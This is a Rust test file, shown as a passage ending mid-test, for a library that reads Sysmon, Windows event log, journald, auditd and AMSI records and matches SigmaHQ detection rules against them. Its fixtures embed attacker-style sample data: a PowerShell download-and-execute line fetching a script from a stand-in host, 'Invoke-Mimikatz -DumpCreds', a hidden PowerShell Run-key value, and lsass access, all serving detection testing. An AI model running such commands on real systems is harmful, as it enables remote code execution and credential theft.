//! Reads `giganto-client`'s host records as events, and matches SigmaHQ
//! rules converted for them. Samples use documentation addresses and
//! example names only.

use std::{
    borrow::Cow,
    collections::BTreeSet,
    io::{Cursor, Write},
    net::IpAddr,
};

use giganto_client::{
    RawEventKind,
    ingest::{
        endpoint::{CollectionMode, EndpointHeader, NetStateSource, OsFamily},
        log::{
            Amsi, AuditRecord, Auditd, EventData, Journald, LogField, LogValue, WindowsEventLog,
        },
        sysmon::{
            CreateRemoteThread, DnsEvent, DriverLoad, FileCreate, FileCreateStreamHash,
            FileCreationTimeChanged, FileDelete, FileDeleteDetected, ImageLoaded,
            NetworkConnection, PipeEvent, ProcessAccess, ProcessCreate, ProcessTampering,
            ProcessTerminated, RawAccessRead, RegistryKeyValueRename, RegistryObjectAddDel,
            RegistryValueSet, SysmonConfigChange, SysmonError, SysmonServiceStateChange,
        },
    },
};
use rulec::{
    Blocklist, Conversion, Event, FieldStatus, FieldValue, catalog_fields, compile,
    convert_sigma_hq, field_status, reason,
};
use zip::{ZipWriter, write::FullFileOptions};

const VERSION_TEXT: &str = "Release Date: 2026-07-09\nLabel: r2026-07-09\n";

const WINDOWS_USER: &str = "EXAMPLE\\alice";

fn header(os: OsFamily) -> EndpointHeader {
    EndpointHeader {
        endpoint_id: Default::default(),
        stream: Default::default(),
        seq: 7,
        event_time: 1_783_598_400_000_000_000,
        collected_at: 1_783_598_400_100_000_000,
        clock_offset: None,
        hostname: "ws01.example.test".to_string(),
        ips: vec!["192.0.2.10".parse().unwrap()],
        default_route_ip: None,
        net_state_source: NetStateSource::Observed,
        os_family: os,
        os_version: "10.0.19045".to_string(),
        collection_mode: CollectionMode::Essential,
        process_key: None,
        schema: 1,
    }
}

fn windows() -> Option<EndpointHeader> {
    Some(header(OsFamily::Windows))
}

fn hashes() -> Vec<String> {
    vec![
        "SHA1=0123456789ABCDEF0123456789ABCDEF01234567".to_string(),
        "MD5=0123456789ABCDEF0123456789ABCDEF".to_string(),
        "SHA256=0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF".to_string(),
        "IMPHASH=FEDCBA9876543210FEDCBA9876543210".to_string(),
    ]
}

fn s(value: &str) -> String {
    value.to_string()
}

fn process_create() -> ProcessCreate {
    ProcessCreate {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{11111111-2222-3333-4444-555555555555}"),
        process_id: 4242,
        image: s("C:\\Windows\\System32\\cmd.exe"),
        file_version: s("10.0.19041.1"),
        description: s("Windows Command Processor"),
        product: s("Microsoft Windows Operating System"),
        company: s("Microsoft Corporation"),
        original_file_name: s("Cmd.Exe"),
        command_line: s("cmd.exe /c whoami /all"),
        current_directory: s("C:\\Users\\alice\\"),
        user: s(WINDOWS_USER),
        logon_guid: s("{11111111-2222-3333-4444-666666666666}"),
        logon_id: 999,
        terminal_session_id: 1,
        integrity_level: s("High"),
        hashes: hashes(),
        parent_process_guid: s("{11111111-2222-3333-4444-777777777777}"),
        parent_process_id: 1000,
        parent_image: s("C:\\Windows\\explorer.exe"),
        parent_command_line: s("C:\\Windows\\Explorer.EXE"),
        parent_user: s(WINDOWS_USER),
        endpoint: windows(),
        logon_id_full: Some(999),
    }
}

fn file_creation_time_changed() -> FileCreationTimeChanged {
    FileCreationTimeChanged {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 1,
        image: s("C:\\Tools\\touch.exe"),
        target_filename: s("C:\\Users\\alice\\AppData\\Local\\Temp\\x.exe"),
        creation_utc_time: 1_600_000_000_000_000_000,
        previous_creation_utc_time: 1_700_000_000_000_000_000,
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn network_connection() -> NetworkConnection {
    NetworkConnection {
        agent_name: s("sysmon"),
        agent_id: s("agent-2"),
        process_guid: s("{guid}"),
        process_id: 3131,
        image: s("/usr/bin/curl"),
        user: s("root"),
        protocol: s("tcp"),
        initiated: true,
        source_is_ipv6: false,
        source_ip: "192.0.2.10".parse().unwrap(),
        source_hostname: String::new(),
        source_port: 51234,
        source_port_name: String::new(),
        destination_is_ipv6: false,
        destination_ip: "203.0.113.7".parse().unwrap(),
        destination_hostname: s("www.example.test"),
        destination_port: 443,
        destination_port_name: String::new(),
        endpoint: Some(header(OsFamily::Linux)),
    }
}

fn sysmon_service_state_change(state: &str) -> SysmonServiceStateChange {
    SysmonServiceStateChange {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        state: s(state),
        version: s("15.15"),
        schema_version: s("4.90"),
        endpoint: windows(),
    }
}

fn process_terminated() -> ProcessTerminated {
    ProcessTerminated {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 77,
        image: s("C:\\Users\\alice\\Downloads\\malware.exe"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn driver_load() -> DriverLoad {
    DriverLoad {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        image_loaded: s("C:\\Windows\\Temp\\evil.sys"),
        hashes: hashes(),
        signed: false,
        signature: String::new(),
        signature_status: s("Unavailable"),
        endpoint: windows(),
    }
}

fn image_loaded() -> ImageLoaded {
    ImageLoaded {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 88,
        image: s("C:\\Windows\\System32\\rundll32.exe"),
        image_loaded: s("C:\\Windows\\System32\\dbghelp.dll"),
        file_version: s("10.0"),
        description: s("Windows Image Helper"),
        product: s("Microsoft Windows Operating System"),
        company: s("Microsoft Corporation"),
        original_file_name: s("DBGHELP.DLL"),
        hashes: hashes(),
        signed: true,
        signature: s("Microsoft Windows"),
        signature_status: s("Valid"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn create_remote_thread() -> CreateRemoteThread {
    CreateRemoteThread {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        source_process_guid: s("{guid-a}"),
        source_process_id: 10,
        source_image: s("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
        target_process_guid: s("{guid-b}"),
        target_process_id: 20,
        target_image: s("C:\\Windows\\System32\\lsass.exe"),
        new_thread_id: 30,
        start_address: s("0x00007FF6D3A21000"),
        start_module: s("-"),
        start_function: s("-"),
        source_user: s(WINDOWS_USER),
        target_user: s("NT AUTHORITY\\SYSTEM"),
        endpoint: windows(),
    }
}

fn raw_access_read() -> RawAccessRead {
    RawAccessRead {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 11,
        image: s("C:\\Tools\\dd.exe"),
        device: s("\\Device\\HarddiskVolume2"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn process_access() -> ProcessAccess {
    ProcessAccess {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        source_process_guid: s("{guid-a}"),
        source_process_id: 12,
        source_thread_id: 13,
        source_image: s("C:\\Tools\\procdump.exe"),
        target_process_guid: s("{guid-b}"),
        target_process_id: 14,
        target_image: s("C:\\Windows\\System32\\lsass.exe"),
        granted_access: u64::MAX,
        call_trace: s(
            "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4c4|C:\\Windows\\System32\\dbghelp.dll+1a2b",
        ),
        source_user: s(WINDOWS_USER),
        target_user: s("NT AUTHORITY\\SYSTEM"),
        endpoint: windows(),
    }
}

fn file_create() -> FileCreate {
    FileCreate {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 15,
        image: s("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
        target_filename: s("C:\\Users\\alice\\AppData\\Local\\Temp\\stage.ps1"),
        creation_utc_time: 1_783_598_400_000_000_000,
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn registry_object_add_del() -> RegistryObjectAddDel {
    RegistryObjectAddDel {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        event_type: s("CreateKey"),
        process_guid: s("{guid}"),
        process_id: 16,
        image: s("C:\\Windows\\regedit.exe"),
        target_object: s(
            "HKU\\S-1-5-21-0-0-0-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        ),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn registry_value_set() -> RegistryValueSet {
    RegistryValueSet {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        event_type: s("SetValue"),
        process_guid: s("{guid}"),
        process_id: 17,
        image: s("C:\\Windows\\regedit.exe"),
        target_object: s("HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\evil"),
        details: s("powershell.exe -nop -w hidden"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn registry_key_value_rename() -> RegistryKeyValueRename {
    RegistryKeyValueRename {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        event_type: s("RenameKey"),
        process_guid: s("{guid}"),
        process_id: 18,
        image: s("C:\\Windows\\regedit.exe"),
        target_object: s("HKLM\\Software\\Example\\old"),
        new_name: s("HKLM\\Software\\Example\\evil"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn file_create_stream_hash() -> FileCreateStreamHash {
    FileCreateStreamHash {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 19,
        image: s("C:\\Program Files\\Browser\\browser.exe"),
        target_filename: s("C:\\Users\\alice\\Downloads\\a.zip:Zone.Identifier"),
        creation_utc_time: 1,
        hash: hashes(),
        contents: s("[ZoneTransfer]  ZoneId=3"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn sysmon_config_change() -> SysmonConfigChange {
    SysmonConfigChange {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        configuration: s("C:\\Windows\\sysmon-config.xml"),
        configuration_file_hash: s(
            "SHA256=0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF",
        ),
        endpoint: windows(),
    }
}

fn pipe_event() -> PipeEvent {
    PipeEvent {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        event_type: s("CreatePipe"),
        process_guid: s("{guid}"),
        process_id: 20,
        pipe_name: s("\\PSHost.123.example"),
        image: s("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn dns_event() -> DnsEvent {
    DnsEvent {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 21,
        query_name: s("c2.example.test"),
        query_status: 0,
        query_results: vec![s("::ffff:203.0.113.7"), s("203.0.113.8")],
        image: s("C:\\Tools\\beacon.exe"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn file_delete() -> FileDelete {
    FileDelete {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 22,
        user: s(WINDOWS_USER),
        image: s("C:\\Windows\\System32\\cmd.exe"),
        target_filename: s("C:\\Windows\\System32\\winevt\\Logs\\Security.evtx"),
        hashes: hashes(),
        is_executable: false,
        archived: true,
        endpoint: windows(),
    }
}

fn process_tampering() -> ProcessTampering {
    ProcessTampering {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 23,
        image: s("C:\\Users\\alice\\hollow.exe"),
        tamper_type: s("Image is replaced"),
        user: s(WINDOWS_USER),
        endpoint: windows(),
    }
}

fn file_delete_detected() -> FileDeleteDetected {
    FileDeleteDetected {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        process_guid: s("{guid}"),
        process_id: 24,
        user: s(WINDOWS_USER),
        image: s("C:\\Tools\\cleanup.exe"),
        target_filename: s("C:\\Users\\alice\\AppData\\Local\\Temp\\lsass.dmp"),
        hashes: hashes(),
        is_executable: false,
        endpoint: windows(),
    }
}

fn sysmon_error(description: &str) -> SysmonError {
    SysmonError {
        agent_name: s("sysmon"),
        agent_id: s("agent-1"),
        id: s("1"),
        description: s(description),
        endpoint: windows(),
    }
}

const ACCESS_DENIED: &str =
    "Failed to open service configuration with error 5 - Last error: Access is denied.";

fn event_data(entries: &[(Option<&str>, &str)]) -> Option<Vec<EventData>> {
    Some(
        entries
            .iter()
            .map(|(name, value)| EventData {
                name: name.map(str::to_string),
                value: (*value).to_string(),
            })
            .collect(),
    )
}

fn windows_event_log(
    channel: &str,
    provider: &str,
    event_id: u16,
    data: &[(Option<&str>, &str)],
) -> WindowsEventLog {
    WindowsEventLog {
        channel: Some(s(channel)),
        provider: Some(s(provider)),
        event_id: Some(event_id),
        version: Some(0),
        level: Some(0),
        task: Some(12544),
        opcode: Some(0),
        keywords: Some(0x8010_0000_0000_0000),
        record_id: Some(123_456),
        computer: Some(s("ws01.example.test")),
        user_sid: Some(s("S-1-5-18")),
        event_data: event_data(data),
        user_data_xml: None,
        endpoint: header(OsFamily::Windows),
    }
}

fn security_4625() -> WindowsEventLog {
    let mut log = windows_event_log(
        "Security",
        "Microsoft-Windows-Security-Auditing",
        4625,
        &[
            (Some("SubjectUserSid"), "S-1-0-0"),
            (Some("SubjectUserName"), "-"),
            (Some("TargetUserName"), "alice"),
            (Some("TargetDomainName"), "EXAMPLE"),
            (Some("Status"), "0xc000006d"),
            (Some("LogonType"), "3"),
            (Some("LogonProcessName"), "NtLmSsp"),
            (Some("AuthenticationPackageName"), "NTLM"),
            (Some("IpAddress"), "203.0.113.7"),
            (Some("IpPort"), "51234"),
        ],
    );
    log.user_sid = None;
    log
}

fn powershell_4104() -> WindowsEventLog {
    let mut log = windows_event_log(
        "Microsoft-Windows-PowerShell/Operational",
        "Microsoft-Windows-PowerShell",
        4104,
        &[
            (Some("MessageNumber"), "1"),
            (Some("MessageTotal"), "1"),
            (
                Some("ScriptBlockText"),
                "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')",
            ),
            (
                Some("ScriptBlockId"),
                "00000000-0000-0000-0000-000000000001",
            ),
            (Some("Path"), ""),
        ],
    );
    log.level = Some(5);
    log
}

fn classic_400() -> WindowsEventLog {
    windows_event_log(
        "Windows PowerShell",
        "PowerShell",
        400,
        &[
            (None, "Available"),
            (None, "None"),
            (
                None,
                "NewEngineState=Available PreviousEngineState=None HostApplication=powershell.exe -enc AAAA",
            ),
        ],
    )
}

fn defender_1116() -> WindowsEventLog {
    windows_event_log(
        "Microsoft-Windows-Windows Defender/Operational",
        "Microsoft-Windows-Windows Defender",
        1116,
        &[
            (Some("Threat Name"), "Virus:DOS/EICAR_Test_File"),
            (Some("Severity Name"), "Severe"),
            (Some("Path"), "file:_C:\\Users\\alice\\Downloads\\eicar.com"),
            (Some("Detection User"), WINDOWS_USER),
        ],
    )
}

fn text_field(name: &str, value: &str) -> LogField {
    LogField {
        name: s(name),
        value: LogValue::Text(s(value)),
    }
}

fn bytes_field(name: &str, value: &[u8]) -> LogField {
    LogField {
        name: s(name),
        value: LogValue::Bytes(value.to_vec()),
    }
}

const SSHD_FAILURE: &str =
    "Failed password for invalid user admin from 203.0.113.7 port 51234 ssh2";

fn journald_sshd(identifier: &str) -> Journald {
    Journald {
        fields: Some(vec![
            text_field("_HOSTNAME", "srv01"),
            text_field("SYSLOG_FACILITY", "10"),
            text_field("SYSLOG_IDENTIFIER", identifier),
            text_field("PRIORITY", "6"),
            text_field("_COMM", identifier),
            text_field("_PID", "4242"),
            text_field("_SYSTEMD_UNIT", "ssh.service"),
            text_field("MESSAGE", SSHD_FAILURE),
        ]),
        endpoint: header(OsFamily::Linux),
    }
}

const SUDO_BYTES: &[u8] = b"alice : COMMAND=/bin/sh \xff\xfe";

fn journald_bytes() -> Journald {
    Journald {
        fields: Some(vec![
            text_field("SYSLOG_IDENTIFIER", "sudo"),
            bytes_field("MESSAGE", SUDO_BYTES),
            text_field("MESSAGE", "second message"),
        ]),
        endpoint: header(OsFamily::Linux),
    }
}

const PROCTITLE: &[u8] = b"curl\0-o\0/tmp/x";

fn auditd() -> Auditd {
    let record = |record_type: &str, fields: Vec<LogField>| AuditRecord {
        record_type: s(record_type),
        fields,
    };
    Auditd {
        serial: Some(8812),
        records: Some(vec![
            record(
                "SYSCALL",
                vec![
                    text_field("arch", "c000003e"),
                    text_field("syscall", "59"),
                    text_field("success", "yes"),
                    text_field("auid", "1000"),
                    text_field("comm", "curl"),
                    text_field("exe", "/usr/bin/curl"),
                    text_field("key", "exec"),
                ],
            ),
            record(
                "EXECVE",
                vec![
                    text_field("argc", "3"),
                    text_field("a0", "curl"),
                    text_field("a1", "-o"),
                    text_field("a2", "/tmp/x"),
                ],
            ),
            record("CWD", vec![text_field("cwd", "/root")]),
            record(
                "PATH",
                vec![
                    text_field("item", "0"),
                    text_field("name", "/usr/bin/curl"),
                    text_field("nametype", "NORMAL"),
                ],
            ),
            record(
                "PATH",
                vec![
                    text_field("item", "1"),
                    text_field("name", "/lib64/ld-linux-x86-64.so.2"),
                    text_field("nametype", "NORMAL"),
                ],
            ),
            record("PROCTITLE", vec![bytes_field("proctitle", PROCTITLE)]),
        ]),
        endpoint: header(OsFamily::Linux),
    }
}

fn amsi() -> Amsi {
    Amsi {
        app_name: s(
            "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.19041.1",
        ),
        app_family: s("powershell"),
        content_name: Some(s("C:\\Users\\alice\\script.ps1")),
        session: Some(u64::MAX),
        process_id: Some(5150),
        process_start_time: Some(1_783_598_400_000_000_000),
        process_image: Some(s(
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        )),
        user_sid: Some(s("S-1-5-21-0-0-0-1001")),
        content_state: s("complete"),
        content_text: Some(s("Invoke-Mimikatz -DumpCreds")),
        content_bytes: Some(b"\x00\x01binary".to_vec()),
        original_size: 26,
        truncated: false,
        content_sha256: s("0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
        stored_sha256: Some(s(
            "fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210",
        )),
        suppressed_count: Some(2),
        provider_dropped: 3,
        endpoint: header(OsFamily::Windows),
    }
}

/// Every Sysmon sample, with its kind and Sysmon event ID.
fn sysmon_samples() -> Vec<(Box<dyn Event>, RawEventKind, i64)> {
    vec![
        (Box::new(process_create()), RawEventKind::ProcessCreate, 1),
        (
            Box::new(file_creation_time_changed()),
            RawEventKind::FileCreateTime,
            2,
        ),
        (
            Box::new(network_connection()),
            RawEventKind::NetworkConnect,
            3,
        ),
        (
            Box::new(sysmon_service_state_change("Stopped")),
            RawEventKind::SysmonServiceStateChange,
            4,
        ),
        (
            Box::new(process_terminated()),
            RawEventKind::ProcessTerminate,
            5,
        ),
        (Box::new(driver_load()), RawEventKind::DriverLoad, 6),
        (Box::new(image_loaded()), RawEventKind::ImageLoad, 7),
        (
            Box::new(create_remote_thread()),
            RawEventKind::CreateRemoteThread,
            8,
        ),
        (Box::new(raw_access_read()), RawEventKind::RawAccessRead, 9),
        (Box::new(process_access()), RawEventKind::ProcessAccess, 10),
        (Box::new(file_create()), RawEventKind::FileCreate, 11),
        (
            Box::new(registry_object_add_del()),
            RawEventKind::RegistryObjectAddDel,
            12,
        ),
        (
            Box::new(registry_value_set()),
            RawEventKind::RegistryValueSet,
            13,
        ),
        (
            Box::new(registry_key_value_rename()),
            RawEventKind::RegistryKeyRename,
            14,
        ),
        (
            Box::new(file_create_stream_hash()),
            RawEventKind::FileCreateStreamHash,
            15,
        ),
        (
            Box::new(sysmon_config_change()),
            RawEventKind::SysmonConfigChange,
            16,
        ),
        (Box::new(pipe_event()), RawEventKind::PipeEvent, 17),
        (Box::new(dns_event()), RawEventKind::DnsQuery, 22),
        (Box::new(file_delete()), RawEventKind::FileDelete, 23),
        (
            Box::new(process_tampering()),
            RawEventKind::ProcessTamper,
            25,
        ),
        (
            Box::new(file_delete_detected()),
            RawEventKind::FileDeleteDetected,
            26,
        ),
        (
            Box::new(sysmon_error(ACCESS_DENIED)),
            RawEventKind::SysmonError,
            255,
        ),
    ]
}

/// Every host sample: the Sysmon ones, then the four log kinds.
fn host_samples() -> Vec<(Box<dyn Event>, RawEventKind)> {
    let mut samples: Vec<_> = sysmon_samples()
        .into_iter()
        .map(|(event, kind, _)| (event, kind))
        .collect();
    samples.push((Box::new(powershell_4104()), RawEventKind::WindowsEventLog));
    samples.push((Box::new(journald_sshd("sshd")), RawEventKind::Journald));
    samples.push((Box::new(auditd()), RawEventKind::Auditd));
    samples.push((Box::new(amsi()), RawEventKind::Amsi));
    samples
}

fn bytes(value: &[u8]) -> FieldValue<'_> {
    FieldValue::Bytes(Cow::Borrowed(value))
}

fn texts<'a>(values: &[&'a str]) -> Vec<FieldValue<'a>> {
    values.iter().map(|v| bytes(v.as_bytes())).collect()
}

#[test]
fn every_host_kind_reads_its_catalog_columns_and_nothing_else() {
    let samples = host_samples();
    assert_eq!(samples.len(), 26);
    let kinds: BTreeSet<_> = samples.iter().map(|(_, kind)| u32::from(*kind)).collect();
    assert_eq!(kinds.len(), 26);
    for (event, kind) in &samples {
        assert_eq!(event.kind(), *kind);
        for name in catalog_fields(*kind).unwrap() {
            let values = event.field(name);
            if *name == "user_data_xml" {
                assert!(values.is_empty());
            } else {
                assert!(!values.is_empty(), "{kind:?} {name}");
            }
        }
        for name in [
            "endpoint",
            "hostname",
            "os_family",
            "endpoint.hostname",
            "nonexistent_column",
            "Image",
            "EventID",
            "event_data.",
            "fields.",
            "properties.CommandLine",
        ] {
            assert!(event.field(name).is_empty(), "{kind:?} {name}");
            assert_eq!(field_status(*kind, name), FieldStatus::NotInKind);
        }
    }
}

#[test]
fn sysmon_columns_follow_the_value_forms() {
    let create = process_create();
    assert_eq!(
        create.field("command_line"),
        texts(&["cmd.exe /c whoami /all"])
    );
    assert_eq!(create.field("logon_id"), vec![FieldValue::Int(999)]);
    assert_eq!(create.field("logon_id_full"), vec![FieldValue::Int(999)]);
    let hashes = hashes();
    let hashes: Vec<_> = hashes.iter().map(String::as_str).collect();
    assert_eq!(create.field("hashes"), texts(&hashes));
    let mut no_full = process_create();
    no_full.logon_id_full = None;
    no_full.hashes.clear();
    assert!(no_full.field("logon_id_full").is_empty());
    assert!(no_full.field("hashes").is_empty());
    let mut empty_user = process_create();
    empty_user.user.clear();
    assert_eq!(empty_user.field("user"), vec![bytes(b"")]);

    let connection = network_connection();
    assert_eq!(
        connection.field("destination_ip"),
        vec![FieldValue::Addr("203.0.113.7".parse::<IpAddr>().unwrap())]
    );
    assert_eq!(
        connection.field("source_ip"),
        vec![FieldValue::Addr("192.0.2.10".parse::<IpAddr>().unwrap())]
    );
    assert_eq!(
        connection.field("destination_port"),
        vec![FieldValue::Int(443)]
    );
    assert_eq!(connection.field("initiated"), texts(&["true"]));
    assert_eq!(connection.field("source_is_ipv6"), texts(&["false"]));
    assert_eq!(connection.field("source_hostname"), vec![bytes(b"")]);

    assert_eq!(
        process_access().field("granted_access"),
        texts(&["18446744073709551615"])
    );
    let mut access = process_access();
    access.granted_access = 0x1010;
    assert_eq!(
        access.field("granted_access"),
        vec![FieldValue::Int(0x1010)]
    );
    assert_eq!(
        file_create().field("creation_utc_time"),
        vec![FieldValue::Int(1_783_598_400_000_000_000)]
    );
    assert_eq!(
        dns_event().field("query_results"),
        texts(&["::ffff:203.0.113.7", "203.0.113.8"])
    );
    assert_eq!(dns_event().field("query_status"), vec![FieldValue::Int(0)]);
    assert_eq!(
        process_tampering().field("tamper_type"),
        texts(&["Image is replaced"])
    );
    assert!(process_tampering().field("type").is_empty());
}

#[test]
fn sysmon_event_ids_and_titles() {
    let samples = sysmon_samples();
    assert_eq!(samples.len(), 22);
    for (event, kind, id) in &samples {
        assert_eq!(event.kind(), *kind);
        assert_eq!(
            event.field("event_id"),
            vec![FieldValue::Int(*id)],
            "{kind:?}"
        );
        let catalog = catalog_fields(*kind).unwrap();
        assert!(catalog.contains(&"event_id"));
        let title = match kind {
            RawEventKind::SysmonServiceStateChange => Some("Sysmon service state changed"),
            RawEventKind::SysmonConfigChange => Some("Sysmon config state changed"),
            RawEventKind::SysmonError => Some("Error report"),
            _ => None,
        };
        assert_eq!(
            catalog.contains(&"event_title"),
            title.is_some(),
            "{kind:?}"
        );
        assert_eq!(
            event.field("event_title"),
            title.map(|t| texts(&[t])).unwrap_or_default(),
            "{kind:?}"
        );
        // A Sysmon kind's ID is its kind number less 30, but for errors.
        if *kind != RawEventKind::SysmonError {
            assert_eq!(i64::from(u32::from(*kind)) - 30, *id);
        }
    }
}

#[test]
fn sysmon_os_family_is_the_header_or_none() {
    assert_eq!(process_create().os_family(), Some(&OsFamily::Windows));
    assert_eq!(network_connection().os_family(), Some(&OsFamily::Linux));
    let mut headless = process_create();
    headless.endpoint = None;
    assert_eq!(headless.os_family(), None);
    let mut error = sysmon_error(ACCESS_DENIED);
    error.endpoint = None;
    assert_eq!(error.os_family(), None);
    assert_eq!(security_4625().os_family(), Some(&OsFamily::Windows));
    assert_eq!(journald_sshd("sshd").os_family(), Some(&OsFamily::Linux));
    assert_eq!(auditd().os_family(), Some(&OsFamily::Linux));
    assert_eq!(amsi().os_family(), Some(&OsFamily::Windows));
}

#[test]
fn windows_event_log_columns_and_event_data() {
    let log = security_4625();
    assert_eq!(log.field("channel"), texts(&["Security"]));
    assert_eq!(log.field("event_id"), vec![FieldValue::Int(4625)]);
    assert_eq!(log.field("task"), vec![FieldValue::Int(12544)]);
    assert_eq!(log.field("record_id"), vec![FieldValue::Int(123_456)]);
    // 0x8010000000000000 does not fit in i64.
    assert_eq!(log.field("keywords"), texts(&["9227875636482146304"]));
    assert!(log.field("user_sid").is_empty());
    assert_eq!(log.field("event_data.TargetUserName"), texts(&["alice"]));
    assert_eq!(log.field("event_data.IpAddress"), texts(&["203.0.113.7"]));
    assert_eq!(log.field("event_data.SubjectUserName"), texts(&["-"]));
    // Names are exact and case-sensitive.
    assert!(log.field("event_data.targetusername").is_empty());
    assert!(log.field("event_data.Target").is_empty());
    assert!(log.field("TargetUserName").is_empty());
    assert!(log.field("event_data").is_empty());

    let ps = powershell_4104();
    assert_eq!(ps.field("level"), vec![FieldValue::Int(5)]);
    assert_eq!(ps.field("event_data.Path"), vec![bytes(b"")]);

    let defender = defender_1116();
    assert_eq!(
        defender.field("event_data.Threat Name"),
        texts(&["Virus:DOS/EICAR_Test_File"])
    );

    // The same name several times gives every value in stored order.
    let repeated = windows_event_log(
        "Security",
        "Microsoft-Windows-Security-Auditing",
        4688,
        &[
            (Some("Privilege"), "SeDebugPrivilege"),
            (Some("Other"), "x"),
            (None, "unnamed"),
            (Some("Privilege"), "SeTcbPrivilege"),
        ],
    );
    assert_eq!(
        repeated.field("event_data.Privilege"),
        texts(&["SeDebugPrivilege", "SeTcbPrivilege"])
    );

    // Unnamed entries belong to no name.
    let classic = classic_400();
    for name in [
        "event_data.",
        "event_data.Data",
        "event_data.None",
        "event_data.0",
    ] {
        assert!(classic.field(name).is_empty(), "{name}");
    }

    // UserData XML is cataloged but never read, nor read by event_data.
    let mut with_xml = windows_event_log("System", "Example-Provider", 7045, &[]);
    with_xml.event_data = None;
    with_xml.user_data_xml = Some(s(
        "<UserData><EventXML><ServiceName>evil</ServiceName><Param1>x</Param1></EventXML></UserData>",
    ));
    assert!(
        catalog_fields(RawEventKind::WindowsEventLog)
            .unwrap()
            .contains(&"user_data_xml")
    );
    assert!(with_xml.field("user_data_xml").is_empty());
    for name in [
        "event_data.ServiceName",
        "event_data.Param1",
        "event_data.UserData",
        "event_data.EventXML",
    ] {
        assert!(with_xml.field(name).is_empty(), "{name}");
    }

    let mut absent = windows_event_log("Security", "P", 1, &[]);
    absent.channel = None;
    absent.event_id = None;
    absent.keywords = None;
    absent.event_data = None;
    assert!(absent.field("channel").is_empty());
    assert!(absent.field("event_id").is_empty());
    assert!(absent.field("keywords").is_empty());
    assert!(absent.field("event_data.TargetUserName").is_empty());
}

#[test]
fn journald_fields_keep_text_bytes_and_repeats() {
    let sshd = journald_sshd("sshd-session");
    assert_eq!(
        sshd.field("fields.SYSLOG_IDENTIFIER"),
        texts(&["sshd-session"])
    );
    assert_eq!(sshd.field("fields.MESSAGE"), texts(&[SSHD_FAILURE]));
    assert!(sshd.field("fields.message").is_empty());
    assert!(sshd.field("MESSAGE").is_empty());
    assert!(sshd.field("fields.").is_empty());

    let sudo = journald_bytes();
    assert_eq!(
        sudo.field("fields.MESSAGE"),
        vec![bytes(SUDO_BYTES), bytes(b"second message")]
    );
    let empty = Journald {
        fields: None,
        endpoint: header(OsFamily::Linux),
    };
    assert!(empty.field("fields.MESSAGE").is_empty());
}

#[test]
fn auditd_reads_records_in_order() {
    let audit = auditd();
    assert_eq!(audit.field("serial"), vec![FieldValue::Int(8812)]);
    assert_eq!(
        audit.field("record_type"),
        texts(&["SYSCALL", "EXECVE", "CWD", "PATH", "PATH", "PROCTITLE"])
    );
    assert_eq!(
        audit.field("fields.name"),
        texts(&["/usr/bin/curl", "/lib64/ld-linux-x86-64.so.2"])
    );
    assert_eq!(audit.field("fields.item"), texts(&["0", "1"]));
    assert_eq!(audit.field("fields.a0"), texts(&["curl"]));
    assert_eq!(audit.field("fields.proctitle"), vec![bytes(PROCTITLE)]);
    assert!(audit.field("fields.missing").is_empty());
    assert!(audit.field("type").is_empty());
    let mut empty = auditd();
    empty.records = None;
    empty.serial = None;
    assert!(empty.field("record_type").is_empty());
    assert!(empty.field("serial").is_empty());
    assert!(empty.field("fields.a0").is_empty());
}

#[test]
fn amsi_columns_follow_the_value_forms() {
    let scan = amsi();
    assert_eq!(scan.field("app_family"), texts(&["powershell"]));
    assert_eq!(
        scan.field("content_text"),
        texts(&["Invoke-Mimikatz -DumpCreds"])
